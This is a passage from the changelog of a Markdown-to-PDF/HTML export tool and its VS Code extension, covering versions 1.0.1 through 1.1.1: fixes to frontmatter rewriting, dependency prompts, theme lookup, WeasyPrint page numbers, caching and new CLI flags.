  already names them. In the Command Palette they appear as
  "Platen Markdown Export: Export as PDF" and so on.

### Fixed

- **The blank line after the frontmatter survives a date stamp or release.**
  Each time an export stamped the revision date or `--release` bumped the
  revision, the empty line between the closing `---` and the first heading was
  deleted from your document. The YAML parser we use counts blank lines after
  the closing delimiter as part of the frontmatter, and the rewrite rebuilt the
  file from what was left. Everything after the closing `---` is now written
  back exactly as it was. Documents that already lost the line need it added
  back by hand once.

## [1.1.1] - 2026-10-02

### Fixed

- **Install Dependencies works while an earlier question is still pending.**
  The dependency question hides in the notification centre after a few seconds
  and stays unanswered until dismissed. In 1.1.0 an ignored question made the
  **Install Dependencies** command do nothing, silently, for the rest of the
  session, and an export that found Node.js missing said nothing either. Only
  a running install now holds other callers back. A question already on screen
  is not repeated, and a question about something new is still asked.

## [1.1.0] - 2026-10-02

### Added

- **Copy buttons on code blocks in the HTML export.** Every code block gets a
  Copy button that copies the code exactly, without line numbers. It is styled
  from the block it sits on, and it confirms in the theme's accent colour.
  `Copy Buttons: false` in the frontmatter keeps buttons only on blocks fenced
  with a `copy` flag (` ```powershell copy `), and `nocopy` opts a single block
  out. The buttons are built by a script in the exported page, so the PDF, which
  runs no JavaScript, is unchanged.

### Fixed

- **An export no longer waits on a dependency question already on screen.** The
  check and the question shared one promise, so an export started while the
  question was up waited for it — and a notification with buttons waits for an
  answer, so that could be forever. It showed up as a CI run whose extension-host
  tests hung for six hours against the question activation raised on a runner
  with none of the dependencies installed. A second caller now returns straight
  away, and what has already been asked is remembered per missing set, so a set
  that changes during a session is asked about again.
- **A passing integration run is no longer failed by its own cleanup.** VS Code
  can still be writing to the throwaway profile when the harness returns, and
  deleting it then failed with ENOTEMPTY.
- **The List of Tables and List of Figures show real page numbers.** Every entry
  printed page 0: the index still laid its entries out with flex, and WeasyPrint
  resolves `target-counter()` to 0 inside a flex item - the reason the TOC was
  moved to `leader()` long ago. The indexes now use the TOC's layout in every
  theme, and a per-theme test keeps it that way.
- **Captions and caption indexes follow `Lang`.** `Lang: nl` now gives
  `Tabel 1.`, `Figuur 1.`, `Lijst van tabellen` and `Lijst van figuren`
  (also German, French and Spanish) instead of English. A regional tag such as
  `nl-NL` counts as its language, for the glossary too.

## [1.0.4] - 2026-09-15

### Changed

- **One question installs everything the extension needs.** It used to ask about
  Node.js in one prompt and WeasyPrint in another, and only asked about
  WeasyPrint at all — so a machine with WeasyPrint but no Chromium found out when
  a Mermaid export failed — while its "Install" quietly installed the draw.io
  desktop app too. Now it checks Node.js, WeasyPrint, Chromium and draw.io when
  it starts and, if anything is missing, asks once, naming all of it. **Install**
  installs every missing piece under one progress notification and ends with one
  message. An export that finds Node.js missing asks the same question instead of
  its own, and never twice in a session. "Don't ask again" is remembered per
  dependency, so something newly missing is still asked about.
- **Exit code 4 names Chromium as well as WeasyPrint.** A missing Chromium exits
  4 too, and the message used to blame WeasyPrint.
- **Replaces the withdrawn 1.0.1 and 1.0.2 releases** (1.0.3 was never published),
  and contains everything listed under them.

### Added

- **`--check-setup` (with `--json`) reports what `--setup` would install**,
  and installs nothing. The extension builds its question from it. It is a flag
  of its own rather than `--setup --dry-run`, so an older CLI refuses it instead
  of ignoring `--dry-run` and installing.

## [1.0.2] - 2026-09-15

### Fixed

- **The release workflow builds its artifacts.** `npm pack --pack-destination
  dist-artifacts` does not create the folder, so the first tag the workflow ever
  ran on (`v1.0.1`) failed before packing anything and got no GitHub Release.
  The folder is now created first.

- **Code no longer turns handwritten in a PDF with a hand-drawn infographic.**
  No theme names a code font, so inline code and code blocks got WeasyPrint's
  bare `monospace`. fontconfig turns that into a real font only through alias
  rules in its configuration. Without them, reported on Windows, it takes
  whichever font scores best. A hand-drawn infographic adds 851tegakizatsu to
  the whole document's fonts, and that font won. The PDF now names monospace
  fonts for each platform (Menlo, Consolas, DejaVu Sans Mono, …) ahead of the
  generic, before the theme's stylesheet, so a theme can still choose its own.
  The HTML export and the preview are unchanged: a browser resolves `monospace`
  itself.

## [1.0.1] - 2026-09-15

### Added

- **Live preview in the document's theme.** VS Code's built-in Markdown preview
  now shows an export document (frontmatter with `Mode`, `Theme` or `Style`) in
  its theme and style — fonts, palette, the style's heading colour, alerts,
  admonitions, tables — while you write, with no setup. Other Markdown files keep
  the preview's own look; `platenMarkdownExport.preview.enabled` turns it off.
  The stylesheets come from the export's own CSS, and the theme is chosen by the
  export's own precedence (`theme` setting → `Theme` → `EXPORT_THEME` →
  `default`). Markdown Preview Enhanced gets the same through **Markdown Export:
  Theme Markdown Preview Enhanced in This Workspace**, which writes a
  `.crossnote/parser.js` (and never replaces one with hooks of your own). Behind
  both is a new CLI flag, `--preview-kit <dir>` (with `--preview-format mpe` for
  MPE). A preview shows the text, not the pages: the cover, running headers,
  page numbers and rendered diagrams remain export-only.

- **The Platen theme**, the house theme for Platen Markdown Export: Songti SC
  headings over Georgia body text, a warm paper cover with paired printer's
  rules, the Platen wordmark, and four ink styles (`Ink`, `Oxblood`, `Forest`,
  `Indigo`). Select it with `Theme: Platen`. It ships its own copies of the
  brand logos and a full feature sample with an editable draw.io diagram.

- **`--pdf-variant`.** Tags the PDF with a conformance level — PDF/A (archival),
  PDF/UA (accessible), or PDF/X (print production) — instead of an ordinary
  PDF, e.g. `--pdf-variant pdf/a-2b`. Passed straight through to WeasyPrint's
  own `--pdf-variant`, validated against its exact enum up front so a typo
  fails with the full list of valid values rather than reaching WeasyPrint as
  a bare usage error. `EXPORT_PDF_VARIANT` sets a default the same way
  `EXPORT_PDF_DPI` does for `--dpi`, and a `PDF Variant` frontmatter field sets
  one per document — precedence is `--pdf-variant` → `PDF Variant` frontmatter
  → `EXPORT_PDF_VARIANT`. Verified end-to-end against a real document, both by
  flag and by frontmatter alone: the exported PDF's XMP metadata carries the
  correct `pdfaid:part`/`pdfaid:conformance`.

- **Card shadows on admonitions and GitHub-style alerts in the HTML export**,
  across every theme (`box-shadow: 0 4px 10px rgba(0, 0, 0, 0.4)`). PDF output
  stays flat on purpose: `box-shadow` reached WeasyPrint in 70.0, but the
  result reads poorly at print resolution, so the rule is scoped to
  `body.html-export` — the class the standalone HTML pipeline already adds for
  exactly this kind of print/screen split — rather than applied everywhere.
  Cover elements were deliberately left alone in both outputs — the revision
  table is `background: transparent` by design (it sits on the cover's own
  gradient or photo) and the logo panel relies on an intentional page-edge
  bleed, neither of which a shadow reads against safely.

- **Mermaid and Graphviz diagrams keep colour emoji when the installed
  WeasyPrint can actually render them**, instead of always stripping them.
  Every diagram used to strip emoji unconditionally: Apple Color Emoji's SBIX
  format used to crash WeasyPrint through Homebrew's FreeType build ("Could
  not load fallback font, bailing out"). Whether that still happens is a
  property of the FreeType build behind one specific binary, not of the
  WeasyPrint version — so rather than gate on a version number, the real
  binary is probed once (a tiny SVG with a color-emoji glyph, rendered to a
  throwaway PDF) and the result cached for the process. The probe itself only
  runs when it can change the outcome: never for an HTML-only export (a real
  browser renders colour emoji natively — WeasyPrint is never involved), and
  never for a document with no Mermaid/Graphviz diagram at all.

- **Graphviz diagrams.** ` ```dot ` and ` ```graphviz ` fences are now laid out
  to SVG and embedded the same way Mermaid diagrams are. Unlike Mermaid it
  needs no headless browser: layout runs through a WASM build of Graphviz
  (`@hpcc-js/wasm-graphviz`) directly in the Node process, so there's no
  browser to launch, no network access to abort, and no `--setup` step —
  `npm install` alone is enough. A diagram that fails to parse falls back to
  an error block and raises a warning, so `--strict` refuses the document the
  same way a broken Mermaid diagram or missing image does. `Figure:` captions,
  the dark-mode inversion and each theme's page-height cap apply to them exactly
  as they do to Mermaid diagrams.

- **Infographics.** ` ```infographic ` fences render
  [AntV Infographic](https://github.com/antvis/infographic)'s declarative
  syntax — lists, sequences, hierarchies, comparisons and charts, 276
  templates — to SVG through the library's own server-side renderer, with no
  browser. Its raw output does not survive WeasyPrint: every label lives in a
  `<foreignObject>`, which WeasyPrint does not draw, so each one is rebuilt as
  native SVG text with the original colour, size, weight and alignment, wrapped
  against Arial's real metrics. Bold text is wrapped the way the library sized
  its box, which cuts the text boxes whose wrapped lines no longer fit from 41
  to 19 across all templates; every one left is a fixed slot holding more text
  than it was designed for, which overflows in a browser too — keep labels
  short. The library's remote font stylesheets are dropped and text is set in
  Arial. An unknown template name is refused, naming the closest real one when
  there is one, instead of the library quietly rendering a different template, and
  syntax it cannot parse fails at once instead of after its 10-second internal
  timeout. The library runs in a worker thread: its server-side DOM shim
  installs browser globals on `globalThis` and never removes them, and there
  they end with the thread instead of lasting for the rest of the export — and
  of a `--watch` session. `@antv/infographic` is pinned to an exact version.
  Every theme's sample document shows one, each in its own subject. Known
  limit: WeasyPrint draws nothing for a shape filled with a partly transparent
  gradient, so in a PDF 15 of the templates lose some shapes — the arrows
  between `sequence-steps-simple`'s steps, for one.

- **The `hand-drawn` theme's font.** That theme sets `font-family:
  851tegakizatsu` and the library expects the face from Ant Group's CDN, through
  the same stylesheet instructions this tool strips — so its sketched shapes
  arrived with every word in Arial. A 53 KB Latin subset of the typeface now
  ships in `assets/fonts/` (28.6 MB original; its licence allows both the subset
  and the redistribution, and `assets/fonts/*.NOTICE.md` is the attribution it
  asks for) and is embedded in each diagram that uses it. Embedded in the SVG
  rather than the page's CSS, because a browser renders an `<img>` SVG as its
  own document that page CSS cannot reach; and the family is quoted, since a CSS
  identifier may not start with a digit and unquoted `851tegakizatsu` voided the
  whole declaration — which is what made Chrome fall back to its default serif
  rather than to Arial. Wrapping is measured in the font's own metrics, so the
  lines match the glyphs drawn.

- **`--infographic-icons <iconify|weavefox|none>`** — where infographic icons
  come from, because the library's only icon source is Ant Group's WeaveFox
  service at `www.weavefox.cn`. Every request the library makes passes through
  a policy this tool enforces. `iconify`, the default, turns a lookup for a
  well-formed icon name (`mdi/home`) into a fetch of that one icon from Iconify
  and answers anything else "not found" without a request, so no document text
  but its icon names leaves the machine. `weavefox` sends lookups to WeaveFox
  unchanged — **data may go to servers in China** — and every export that did
  says so, and how many. `none` sends nothing. Also `EXPORT_INFOGRAPHIC_ICONS`,
  and in the VS Code extension a `platenMarkdownExport.infographicIcons`
  setting that is machine-scoped and warns, with a one-click way back, when
  switched to WeaveFox. There is deliberately no frontmatter key: a document you
  received must not be able to opt your machine into sending its text to a
  third party. An icon Iconify does not have is a counted warning, so
  `--strict` catches a typo; icons left out under `none` are not, since that
  was your choice.

### Changed

- **Every diagram figure now carries a shared `diagram-figure` class** beside
  its renderer's own (`mermaid-figure`, `graphviz-figure`,
  `infographic-figure`), and the built-in themes' page-height cap, the dark-mode
  inversion and `Figure:` captions target it. A theme of your own that styles
  `.mermaid-figure > img` still reaches Mermaid diagrams, but not the others —
  change it to `.diagram-figure > img`.

- **The status bar now says whether saving the open document will export it.**
  Export on save is deliberately silent — it runs on every save, and a
  notification each time would be unbearable — but silence and "not working"
  look identical. Reported as "the export does not trigger on save" when it was
  triggering: the outputs carried the same timestamp as the save, and what had
  actually happened was a release renaming them from `_Rev4` to `_Rev5`, so the
  file being watched stopped changing.

  With a Markdown document open the indicator is always present, and its tooltip
  names the reason when a save will *not* export: the setting is off, the
  document declares no `Mode:`, or it sets `Export On Save: false`. It reads the
  same predicate the save handler does, so the indicator and the behaviour cannot
  drift — they were the same question asked in two places.

### Fixed

- **Mermaid diagrams render from the VS Code extension again.** The bundler
  deletes packages the CLI cannot reach, and it started that walk from
  `dependencies` only. Once `playwright` became an `optionalDependency`, nothing
  reached it, so every `.vsix` shipped without it. Exporting a Mermaid diagram
  then failed with "Playwright is not installed", and `npm install playwright`
  could not help, because the bundled CLI only loads packages from its own
  folder. The extension's Chromium setup failed the same way. The walk now
  starts from `optionalDependencies` too, and the bundler fails the build when
  any of the CLI's dependencies is missing from the bundle. Its smoke test
  renders no Mermaid, so before this nothing checked.

- **Cover tables now use the theme's body font.** Every theme's cover set the
  revision table and the document-details rows in `--font-heading`, while the
  tables in the document use the body font. That only shows where the two fonts
  differ: Modern's cover tables were in Rubik while its body uses Valley Sans.
  They now use `--font-body` in every theme. The cover title, subtitle, slogan
  and address keep the heading font. Tests fail if a theme sets a font on
  document tables, or anything but `--font-body` on cover tables.

- **The abbreviation glossary now looks like every other table in the theme.**
  Each theme carried a `.glossary-table` block that overrode its own table
  styling, and only partly. It gave the glossary its own font size, grey rules
  and a transparent header, but where the theme's own table selector was more
  specific, part of the override lost. So the glossary was the one table that
  matched neither its theme nor its own intended look. The block is gone from
  every theme, along with its dark-mode counterpart in the HTML export. Only the
  page break and a bold, non-wrapping abbreviation column remain, and a test
  fails if any theme styles `.glossary-table` again.

- **TOC page numbers in every theme's table of contents now resolve to real
  page numbers instead of `0`.** All 12 shipped themes built the TOC's dot
  leader and page number as one flex row (`display: flex` on the entry,
  `target-counter(attr(href), page)` in a `::before` flex item). WeasyPrint
  70's `target-counter()` silently resolves to `0` when its generated content
  sits inside a flex item — verified with an identical rule outside a flex
  container, which resolves correctly — so every PDF's table of contents
  showed `0` for every single entry, regardless of theme or document size.
  Reproduced in a two-heading test document with the default theme, so it was
  never specific to one theme or one document's complexity.

  Fixed by dropping flex entirely for the PDF pipeline and using `leader()`
  — the CSS Paged Media primitive built for exactly this "text … dots … page
  number" shape — alongside `target-counter()` in a single `::after`. The
  standalone HTML export pipeline (`.html-export` on `<body>`) keeps the
  original flex + `border-bottom` dot leader with no page number, since
  `leader()`/`target-counter()` are print-only CSS no browser implements —
  Chrome drops an unrecognized `content` declaration entirely, which would
  otherwise have silently removed the HTML export's dot leader too.

- **A document using an external theme now exports from anywhere, not just the
  extension.** `--theme-path` has to be supplied on every invocation, so the VS
  Code extension (which passes it from a setting) exported fine while the same
  document from a task, a terminal or CI failed with `Theme not found` — naming a
  theme that *is* installed, just not on that run's search path.

  A document is not portable if the only place its theme is known is one editor's
  settings. The search path is now also discovered: a `platen-markdown-export.json`
  beside the document, or anywhere above it, may declare `themePaths`. It is found
  by walking up from the **document** rather than the working directory, so it
  works whatever the command was run from; relative entries resolve against the
  config file, which is what makes a committed `./themes` work on every checkout;
  `~` expands. A per-user file at `~/.config/platen-markdown-export/config.json`
  (`%APPDATA%` on Windows) sets a machine-wide default.

  Precedence: `--theme-path` → `EXPORT_THEME_PATH` → nearest project config → user
  config. The more deliberate the source, the more it wins.

- **The wizard writes the name a theme calls itself, not the folder it sits in.**
  It wrote `Theme: acme-theme` — an artefact of one machine's layout — where the
  theme's manifest declares `Acme`. The declared name is the theme's identity: it
  is what the cover shows, it survives the folder being moved or renamed, and it
  is what someone would have typed by hand. Both still resolve, so documents the
  wizard has already written keep working.

- **`Theme not found` now names the durable fix**, not just what was searched: a
  config file recorded beside the work, rather than a flag remembered per
  invocation.

- **Both context menus now carry one "Markdown Export" submenu.** The commands
  were declared and rendering — in a *custom* group, which VS Code appends after
  every predefined one. Five flat entries therefore landed below Cut/Copy/Paste
  and Command Palette in the editor, and below Delete in the explorer: present,
  and easy to miss entirely.

  One shared submenu now sits in `1_modification` in the editor (beside Format
  Document) and at the end of `navigation` in the explorer (beside Open). Inside,
  the frontmatter commands come first, then the export modes and the release.

  Right-clicking a *folder* offers only the new-document wizard — a folder is not
  a document, so exporting or releasing it means nothing. That is done with
  `!explorerResourceIsFolder`, which is unset in an editor, so the full set still
  shows when right-clicking inside a document.

  Four assertions cover the class of bug rather than the instance: no entry in
  either context menu may sit in a custom group; every referenced submenu must be
  declared and non-empty (an entry pointing at an undeclared id is dropped
  silently, with nothing in the UI to say why); a folder is offered only what
  applies to one; and the every-command-on-both-menus check follows submenus,
  since what matters is that a right-click can reach a command, not which level
  it is declared on.

- **The frontmatter wizard was unreachable from a Markdown file.** It was
  registered, worked, and had passing tests — while appearing only on the
  *explorer* context menu and in the command palette. Right-clicking inside an
  open document showed the static template and no wizard, which is exactly where
  someone looks for one.

  Registration is not discoverability, and the tests asserted the former. They now
  assert that every document command appears on **both** context menus, that
  nothing is gated on a `when: "true"` literal (a command is palette-visible by
  default; such an entry can only ever hide it), and that the frontmatter commands
  are findable by searching for the word "frontmatter" — which
  "New Document (wizard)…" was not.

- **`--theme-path` now accepts a theme folder, not only a folder of theme
  folders.** Pointing it at `~/Dev/my-theme` — which is what "add my external
  theme" means to anyone holding one — found nothing, and the export then failed
  with `Theme not found: "X"`, naming the theme rather than the folder that did
  not contain it. That sends you looking in exactly the wrong place. A root that
  holds a `theme.json` directly is now itself a theme; a root of theme folders
  still works as before.

- **A theme resolves by the name its manifest declares, as well as its folder's.**
  Every theme that ships here disagrees with its own directory —
  `markedapp-byword` calls itself `Byword`, `roryg-ghostwriter` calls itself
  `Ghostwriter` — and only the directory name resolved. That went unnoticed
  because the bundled folders happen to be named closely enough, and it surfaced
  the moment an external theme in a folder called `acme-theme` declared itself
  `Acme` and a document reasonably wrote `Theme: Acme`.

  Listings keep showing the folder name, which is the identity every document,
  script and CI job already uses; the declared name is shown beside it and
  accepted as an alias.

- **A failed theme lookup says what IS available.** It listed the directories it
  had searched, which asks you to go and check them by hand. It now names the
  themes it found, with both spellings where they differ.

### Added

- **External theme folders.** `--theme` always accepted a directory; what
  `--theme-path` (and `EXPORT_THEME_PATH`) add is *discovery* — point the tool at
  a folder of themes and they can be listed, picked and validated by name rather
  than only exported with by path. An external theme shadows a built-in of the
  same name, which is how you override the bundled `default`, and the run says so
  when it happens.

  A CLI concept rather than an editor setting on purpose: the terminal, the VS
  Code extension and anything else driving this tool have to agree about which
  themes exist. `--list-themes --json` reports each theme's directory and source
  so a UI can read it without scraping the human listing.

- **`--inspect`** prints a document's resolved frontmatter as JSON and stops —
  reads the document, renders nothing, writes nothing. It answers questions
  tooling has to ask *before* acting: the extension checks whether the revision it
  is about to release already carries a note. The resolved view, not the raw YAML,
  so a caller does not re-implement mode normalisation, revision precedence or
  `isReleasedStatus`.

- **`--release-note <text>`** sets the `Remarks` of the revision being released —
  the current last `Revisions` row, describing the work being signed off, which is
  the row the cover's revision table shows. `--release` still appends the next
  row with an empty remark of its own, because nothing has happened in it yet. A
  usage error without `--release`: a note with nothing to attach it to would
  otherwise vanish while the export looked like it succeeded.

- **`--init --answers <file.json>`** fills the frontmatter scaffold in from an
  answer object instead of the placeholders. Answered values are quoted only where
  YAML requires it, so a title with a colon, an author with a comma and a status
  of `No` all survive — and the plain `--init` output is byte-identical to before.

- **VS Code: a frontmatter wizard for the document you already have open.**
  *Markdown Export: Frontmatter Wizard (fill in this document)…* asks the same
  questions the new-document wizard asks and inserts the result at the top of the
  current file — into the buffer, so it lands in the undo stack — refusing a
  document that already has a block, as the static insert does. `insertFrontmatter`
  drops a template with placeholders to edit by hand and `newDocument` only ever
  creates a new file; a document you had already started had neither.

- **VS Code: a new-document wizard.** *Markdown Export: New Document (wizard)…*
  walks through title, author, theme, cover style, export mode and the optional
  document controls, then writes the file. The frontmatter comes from the CLI's
  own `--init --answers`, so there is one implementation of the scaffold and it is
  the one the exporter parses.

- **VS Code: external theme management.** *Add External Theme Folder…* registers a
  folder after asking the CLI whether it actually contains themes — a mistyped
  path otherwise fails later, at export time, as "Theme not found", which names
  the theme rather than the folder and sends you looking in the wrong place.
  *Select Theme…* picks from every theme the CLI can see, built-in and external.
  Backed by a new `platenMarkdownExport.themePaths` setting, plus
  `platenMarkdownExport.defaultAuthor` for the wizard.

- **Extension-host integration tests.** `vscode-extension/npm run test:integration`
  launches a real VS Code and drives the commands inside it: that the ids in the
  manifest are the ids `activate()` registers, that the new settings resolve with
  their declared defaults, that the wizard's prompts end in the document they
  describe, and that the release prompt appears only when the outgoing revision
  has no note — and that dismissing it abandons the release rather than cutting
  one silently.

  The prompts are stubbed rather than clicked: the host and the suite share one
  `vscode` module instance, so replacing `window.showInputBox` replaces the one
  the extension calls. This half used to be covered by pressing F5, which is the
  slowest check in the project and the one most likely to be skipped. Runs in CI
  under `xvfb`; the launcher reuses an installed VS Code on a developer machine.

### Changed

- **VS Code: releasing is on the context menus, and asks for the note.** The
  release command existed but was reachable only from the command palette. It is
  now on the editor and explorer context menus for any Markdown file, and it
  prompts for a release note when — and only when — the revision being released
  has none. Escape abandons the release; an empty box releases without a note,
  which is exactly what happened before the prompt existed. A document the CLI
  cannot read does not prompt: `--release` reports that problem itself, in its own
  words, rather than through a question that could not be asked accurately.

- **`yamlScalar`** joins `yamlQuote`: bare where that is safe, quoted where it is
  not. `yamlQuote` always quotes, which is right for an author carried into an
  appended revisions row and wrong for the `--init` scaffold — people read that as
  documentation, and quoting all of it turns every example line into
  `Title: "Document Title"` for the benefit of the rare value that needs it.

### Fixed

- **A stylesheet that could not be fully inlined is no longer cached.** Every
  failure path in the icon-font inliner *removes* what it could not fetch — a
  dropped `@import`, a `url()` left pointing at the network — and then returned
  normally, which read as success to a caller that only looked at the resulting
  string. That caller wrote the string to the permanent on-disk cache. One
  transient CDN blip therefore produced a silently wrong export **forever**:
  every later run logged `Icon font ready: … (disk cache)`, made no network
  request at all, and raised no warning, so not even `--strict` could see it. The
  only remedy was knowing `--clear-cache` existed.

  `inlineCssRecursive` and `inlineFontsInCss` now report whether the inline was
  complete, and only a complete one earns a cache entry. A degraded run says so,
  every run, and retries the next time.

- **`data-src` is no longer mistaken for `src`.** `images.ts` matched `src=`
  without requiring whitespace before it, so it also matched the tail of
  `data-src=`. A `<img data-src="lazy.png">` was reported as a missing image
  (exit 6 under `--strict`), and on a tag carrying both attributes the inlined
  data URI was written into `data-src` while the real `src` kept pointing at a
  local file — leaving the "self-contained" HTML export unable to reach its own
  images, and carrying a large dead payload besides.

  The rule was already right in `drawio.ts` and `stylesheets.ts`; it had simply
  never been propagated. All three now share `attributes.ts`.

- **A rejected CSS `@import` is no longer replayed for the rest of a `--watch`
  session.** The in-process import map cached promises, including rejected ones,
  and `--watch` re-enters `main()` in the same process — so one transient failure
  disabled icon fonts until the process was restarted, with nothing retrying.
  Rejections are now evicted where they are caught, and the map is cleared per
  run.

- **`prependPath` used a hardcoded `;` separator.** Correct on Windows, where it
  was the only caller; wrong everywhere else, and the macOS installer now uses
  the same seam. It uses `path.delimiter`.

### Changed

- **`playwright` is now an `optionalDependency`.** It is a whole
  browser-automation library, plus a browser binary, carried for one feature most
  documents never use — and `mermaid.ts` already loaded it lazily. An install that
  cannot fetch it (an offline registry, an unsupported platform) now succeeds
  instead of failing outright, and a document containing a Mermaid diagram fails
  with a sentence naming the remedy instead of a `MODULE_NOT_FOUND` stack trace
  under the generic exit 1. A missing *package* and a missing *browser* are told
  apart, because they need different commands to fix.

  To drop it deliberately, uninstall the package. `npm install --omit=optional`
  is **not** the way: the flag is not package-scoped, and sharp ships its own
  platform binaries as optional dependencies, so omitting them breaks image
  handling with a far worse error.

- **Phosphor icons load from jsDelivr rather than unpkg.** Byte-for-byte the same
  files (verified: 78 131 bytes for `src/regular/style.css` from either), but
  unpkg is a single origin with a history of rate-limiting, and Phosphor is the
  icon font that fails hardest when a fetch drops — every weight arrives through
  an `@import`. Font Awesome stays on cdnjs, which does not carry Phosphor at all.

- **Cache entries carry a schema stamp.** `CACHE_SCHEMA` is part of every entry
  filename, so a release that changes how CSS is flattened or an image is encoded
  cannot keep serving output built by the previous one. Stale-schema entries are
  swept on the next write rather than accumulating.

- **Two exports racing for one document now give the same advice wherever it is
  detected.** The revision-*bump* guard said only "skipping the revision bump",
  which read as noise — so a release you thought you had cut silently had not
  been. Both guards now share `CONCURRENT_EXPORT_HINT` and name the fix.

### Added

- **`npm run check`** — every gate CI runs, in CI's order
  (`check:versions`, `check:changelog`, `lint`, `test`, `verify:pdf`). Two of
  those were reachable only on a runner: `check:changelog` failed *after* a tag
  was pushed, and nothing prompted anyone to run `verify:pdf` locally, so a
  rendering regression reached CI before its author saw it. `verify:pdf` reports
  a skip on a machine with no WeasyPrint; CI passes `--require` so it is never
  skipped there.

- **`attributes.ts`** — one place to read and write an HTML attribute
  (`attrOf`, `setAttr`, `attrValues`, `findTags`, `tagWithAttrValue`). Three
  modules had each grown their own pattern, each added after a user found the
  previous one ignoring a spelling `html: true` allows; six copies, two rules
  between them, and one module missing the second. Consolidated, and pinned by
  `src/tests/attributes.test.ts`.

- **`executeExport`** — the doing half of `main()`, split out so the rules that
  lived at the bottom of a 264-line function are directly testable: the shared
  render happening once, the source stamp being earned by the first output that
  lands, the revision bump waiting for every output, and `--strict` being judged
  after the output is written. `main()` is 264 → 166 lines.

- **Tests for the macOS installer ladder and the icon-font disk cache**, neither
  of which had any. Coverage floors ratcheted 85/80/80 → 88/82/82 (measured
  90.67 / 83.67 / 84.01).

### Breaking

- **Upgrading brings a new Playwright, so re-run `--setup` before your next
  Mermaid export.** Playwright pins its browser build to the package version, so
  moving `playwright` orphans the Chromium already on your machine — 1.63.0 wants
  `chromium-1243` where 1.62.1 used `chromium-1234`. The export fails partway
  through with `Chromium for Playwright is not installed`, and the fix is exactly
  what that message says: `platen-markdown-export --setup`, or
  `npx playwright install chromium`.

  Nothing in CI can catch this on your behalf, and it is worth knowing why: every
  job installs the browser fresh against whatever `playwright` is in the
  lockfile, so no run ever has an existing install to invalidate. Only a real
  upgrade does. `--dry-run` now checks for the browser when a document contains
  Mermaid, so `--dry-run --strict` catches it before a real export does.

  Documents with no Mermaid diagrams are unaffected — Chromium is only loaded to
  render one.

- **Cutting a release now takes `--release`.** It used to happen on *any* export
  of a document whose `Status` was `Released`: the `Revisions` row appended, every
  `Revision:` scalar bumped, the status reset. That is right for the export you
  meant as a release and wrong for the other three ways an export happens — the
  VS Code extension firing on save, a CI run, a colleague re-exporting to read it
  — and holding it back took three separate switches (`--no-bump`,
  `--no-revision-bump`, `Export On Save: false`). A default nobody wants, with
  machinery to turn it off, is the wrong way round.

  `Status: Released` still guards it: the status is the document declaring it is
  final, the flag is you saying cut it now. The revision *date* is still stamped
  by every export, so an exported file and its source never disagree about the
  document's date.

  **To migrate:** add `--release` to the export you use to cut a release, or use
  the extension's new **Markdown Export: Export and cut a release** command.
  `--no-revision-bump` is still accepted and now does nothing.
- **Node.js ≥ 20.9 is now required** (was ≥ 18). sharp 0.35, taken to clear four
  high-severity libvips CVEs, declares `engines.node: ">=20.9.0"`, and its
  prebuilt binaries do not load on 18 at all — the suite fails outright with
  "Could not load the sharp module". Node 18 went end-of-life in April 2025, so
  the alternative was shipping a known-vulnerable image library in order to stay
  compatible with an unsupported runtime. The CI floor moved with it.

### Added

- `--dry-run`: validate a document and report what it *would* write, without
  rendering or writing anything. Checks the theme, style and colour keys, the
  stylesheet, the output paths, that WeasyPrint is present for a `pdf` mode and
  that Chromium is present for a document with Mermaid. For a Markdown input it
  also renders the markdown, so an unresolved `[!include]` and a missing local
  image are reported too; an `.html` input is not scanned for either yet. The
  source document is left byte-for-byte as it was found. It exists
  because `Mode:` in the frontmatter had no CLI override meaning "produce
  nothing", so a document could not be checked without also producing a file.
- `--strict`: exit 6 if the run raised any warning — a missing image, an
  unresolved include, a font that failed to fetch. An export with a broken
  reference otherwise exits 0 and writes the file anyway, with the dead
  reference in it; right for a draft, wrong for a pipeline, which had no way to
  notice. The output is still written under `--strict` and only the exit code
  refuses it, because seeing the broken artifact is usually how you work out
  what the warning meant. `--dry-run --strict` is the pre-commit shape: it
  refuses a broken document without producing a file.
- `--init`: print a starter frontmatter block on stdout —
  `platen-markdown-export --init > report.md`. The VS Code extension could
  already scaffold one; there was no way to start a document without it. It
  prints rather than writes because the CLI has no business creating or editing
  a file the user has not named.
- `--clear-cache`: delete the on-disk cache of immutable remote assets (icon-font
  CSS, Twemoji) and exit. Entries there are trusted on the next read and inlined
  straight into a PDF, and nothing expires them — so a truncated write or a bad
  fetch was served happily forever, and the only remedy was knowing the
  platform's cache path and deleting it by hand.
- **`paletteNames` in `theme.json`** — optional per-palette naming for the CSS a
  palette generates: `slug` replaces the lowercased palette name in
  `--<slug>-<stop>`, `aliases` add extra class spellings beside
  `.<theme>-<slug>-scheme`. For a theme ported from another project whose
  variable and class names documents may already carry. It replaces a hardcoded
  table in `src/css.ts` that named one private theme's palettes, so every
  checkout of the exporter carried that theme's vocabulary. Documented in
  `docs/THEMES.md`.
- `npm run verify:pdf:all` and a CI job that renders the fixture through **every**
  shipped theme, not just the default one. `cover.test.ts` asserts each theme's
  cover template carries the right token slots, but a template can hold every
  slot and still fail to lay out — and only one theme was ever actually rendered
  on a commit. `release.yml` runs the same matrix, so the release gate is no
  longer weaker than the pull-request gate.
- `npm run verify:samples` and a weekly `Render the sample documents` workflow
  that exports all twelve `themes/*/sample *.md`. Those are the showcase and the
  de-facto documentation — what a new user copies from — and nothing rendered
  them on a commit, so a sample that had rotted was invisible until somebody
  tried it. Scheduled rather than per-PR because they need Chromium, draw.io and
  the network, which the minimal fixture deliberately does not.
- `check:versions` now refuses `@types/vscode` ahead of `engines.vscode`. The
  types say which VS Code API the extension compiles against and the engine says
  the oldest VS Code it claims to run on; ahead of the engine, the code can call
  an API the declared minimum does not have, and `vsce` refuses to package it at
  all. Nothing in CI runs `vsce` — only the release workflow does — so a grouped
  dependency bump of it passed every pull-request check and would have failed
  while cutting a release.
- `platenMarkdownExport.strict` setting in the VS Code extension, mapping to the
  CLI's `--strict`.
- `--no-revision-bump`: skip only the post-release revision bump while still
  stamping the revision date. The VS Code extension passes it on every
  save-triggered export, so an automatic export never cuts a release.
- End-to-end PDF verification (`npm run verify:pdf`, plus a CI job) that exports a
  real PDF through WeasyPrint and asserts the page tree is readable. The unit
  suite deliberately never runs WeasyPrint, so nothing previously exercised the
  tool's actual output on a commit.
- `npm run watch` for an incremental TypeScript rebuild.
- `npm run version:set -- <version>` to set the version everywhere it has to
  agree — both manifests and both lockfiles.
- `--watch`: re-export whenever the input document changes, until interrupted.
  Recognises the export's own write-back to the source by content, so it neither
  loops on itself nor drops an edit made during a run.
- `Export On Save: false` frontmatter — a per-document opt-out from the VS Code
  extension's export-on-save, for a document that should be exported by hand.
